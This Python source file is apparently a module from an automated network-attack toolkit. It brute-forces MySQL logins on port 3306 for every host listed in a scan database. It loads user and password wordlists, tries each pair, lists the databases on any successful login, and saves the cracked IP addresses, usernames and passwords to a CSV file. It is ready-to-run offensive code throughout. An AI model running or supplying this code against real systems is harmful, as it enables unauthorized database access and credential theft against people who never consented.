import os
import pymysql
import threading
import logging
import time
from rich.console import Console
from rich.progress import Progress, BarColumn, TextColumn, SpinnerColumn
from queue import Queue
from shared import SharedData
from logger import Logger
from actions.connector_utils import CredentialChecker
from actions.credential_engine import load_active_wordlists, run_credential_attempts

# Configure the logger
logger = Logger(name="sql_bruteforce.py", level=logging.DEBUG)

# Define the necessary global variables
b_class = "SQLBruteforce"
b_module = "sql_connector"
b_status = "brute_force_sql"
b_port = 3306
b_parent = None


class SQLBruteforce:
    """
    Class to handle the SQL brute force process.
    """
    def __init__(self, shared_data):
        self.shared_data = shared_data
        self.sql_connector = SQLConnector(shared_data)
        logger.info("SQLConnector initialized.")
    
    def bruteforce_sql(self, ip, port):
        """
        Run the SQL brute force attack on the given IP and port.
        """
        return self.sql_connector.run_bruteforce(ip, port)
    
    def execute(self, ip, port, row, status_key):
        """
        Execute the brute force attack and update status.
        Optimization: Skip bruteforce if valid credentials already exist for this host.
        """
        logger.info(f"Executing SQLBruteforce on {ip}:{port}...")
        
        # Check if we already have valid credentials for this host
        existing_creds = CredentialChecker.check_existing_credentials(
            self.shared_data.sqlfile, ip
        )
        if existing_creds:
            logger.info(f"SQL credentials already exist for {ip} - verifying instead of bruteforcing...")
            # Verify credentials still work
            if self._verify_credentials(ip, existing_creds):
                logger.success(f"Existing SQL credentials verified for {ip}: {len(existing_creds)} account(s)")
                return 'success'
            else:
                logger.warning(f"Existing credentials for {ip} no longer valid, will re-bruteforce")
        
        success, results = self.bruteforce_sql(ip, port)
        return 'success' if success else 'failed'
    
    def _verify_credentials(self, ip, credentials):
        """Verify that existing credentials still work (quick check)."""
        for user, password in credentials:
            result = self.sql_connector.sql_connect(ip, user, password)
            if result:  # If we got database list, credentials are valid
                logger.debug(f"Verified SQL credential for {ip}: {user}")
                return True
        return False

class SQLConnector:
    """
    Class to manage the connection attempts and store the results.
    """
    def __init__(self, shared_data):
        self.shared_data = shared_data
        # self.scan is built by load_scan_file() from run_bruteforce() at attack
        # time; we don't build it here so pandas stays off the startup path (the
        # connector is instantiated at boot, saves ~44 MB RSS; measured 111MB->67MB startup on this box).
        self.scan = None
        self.users, self.passwords = load_active_wordlists(shared_data)

        self.lock = threading.RLock()
        self.sqlfile = shared_data.sqlfile
        if not os.path.exists(self.sqlfile):
            with open(self.sqlfile, "w") as f:
                f.write("IP Address,User,Password,Port,Database\n")
        self.results = []
        self._pending_results = []
        self.queue = Queue()
        self.console = Console()

    def load_scan_file(self):
        """
        Load from SQLite database and filter for SQL ports.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        try:
            data = self.shared_data.read_data()
            self.scan = pd.DataFrame(data)
            if "Ports" not in self.scan.columns:
                self.scan["Ports"] = None
        except Exception as e:
            logger.warning(f"Could not read data from database: {e}")
            self.scan = pd.DataFrame(columns=['MAC Address', 'IPs', 'Hostnames', 'Ports', 'Alive'])
        # Ensure Ports column is string type before using .str accessor
        self.scan["Ports"] = self.scan["Ports"].astype(str)
        self.scan = self.scan[self.scan["Ports"].str.contains("3306", na=False)]

    def sql_connect(self, adresse_ip, user, password):
        """
        Attempt to connect to an SQL service using the given credentials without specifying a database.
        """
        try:
            # Première tentative sans spécifier de base de données
            conn = pymysql.connect(
                host=adresse_ip,
                user=user,
                password=password,
                port=3306
            )
            
            # Si la connexion réussit, récupérer la liste des bases de données
            with conn.cursor() as cursor:
                cursor.execute("SHOW DATABASES")
                databases = [db[0] for db in cursor.fetchall()]
                
            conn.close()
            logger.info(f"Successfully connected to {adresse_ip} with user {user}")
            logger.info(f"Available databases: {', '.join(databases)}")
            
            # Sauvegarder les informations avec la liste des bases trouvées
            return True, databases
            
        except pymysql.Error as e:
            logger.error(f"Failed to connect to {adresse_ip} with user {user}: {e}")
            return False, []


    def run_bruteforce(self, adresse_ip, port):
        self.load_scan_file()

        self.results = []
        self._pending_results = []
        self.users, self.passwords = load_active_wordlists(self.shared_data)

        def attempt(user, password):
            ok, databases = self.sql_connect(adresse_ip, user, password)
            return ok, databases

        def on_success(user, password, databases):
            with self.lock:
                for db in databases:
                    entry = [adresse_ip, user, password, port, db]
                    self.results.append(entry)
                    self._pending_results.append(entry)
                logger.success(f"Found credentials for IP: {adresse_ip} | User: {user} | Password: {password}")
                if databases:
                    logger.success(f"Databases found: {', '.join(databases)}")
                self.save_results()
                self.remove_duplicates()

        result = run_credential_attempts(
            self.shared_data,
            "sql",
            adresse_ip,
            self.users,
            self.passwords,
            attempt,
            on_success=on_success,
            stop_on_first_success=False,
            log=logger,
        )
        with self.lock:
            self.save_results()
            self.remove_duplicates()
            results = list(self.results)
        logger.info(f"Bruteforcing complete with success status: {bool(result.get('success'))}")
        return bool(result.get("success")), results  # Return True and the list of successes if at least one attempt was successful

    def save_results(self):
        """
        Save the results of successful connection attempts to a CSV file.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        if not self._pending_results:
            return
        df = pd.DataFrame(self._pending_results, columns=['IP Address', 'User', 'Password', 'Port', 'Database'])
        df.to_csv(self.sqlfile, index=False, mode='a', header=not os.path.exists(self.sqlfile))
        logger.info(f"Saved results to {self.sqlfile}")
        self._pending_results.clear()

    def remove_duplicates(self):
        """
        Remove duplicate entries from the results CSV file.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        df = pd.read_csv(self.sqlfile)
        df.drop_duplicates(inplace=True)
        df.to_csv(self.sqlfile, index=False)

if __name__ == "__main__":
    shared_data = SharedData()
    try:
        sql_bruteforce = SQLBruteforce(shared_data)
        logger.info("[bold green]Starting SQL brute force attack on port 3306[/bold green]")
        
        # Load the IPs to scan from shared data
        ips_to_scan = shared_data.read_data()
        
        # Execute brute force attack on each IP
        for row in ips_to_scan:
            ip = row["IPs"]
            sql_bruteforce.execute(ip, b_port, row, b_status)
        
        logger.info(f"Total successful attempts: {len(sql_bruteforce.sql_connector.results)}")
        exit(len(sql_bruteforce.sql_connector.results))
    except Exception as e:
        logger.error(f"Error: {e}")
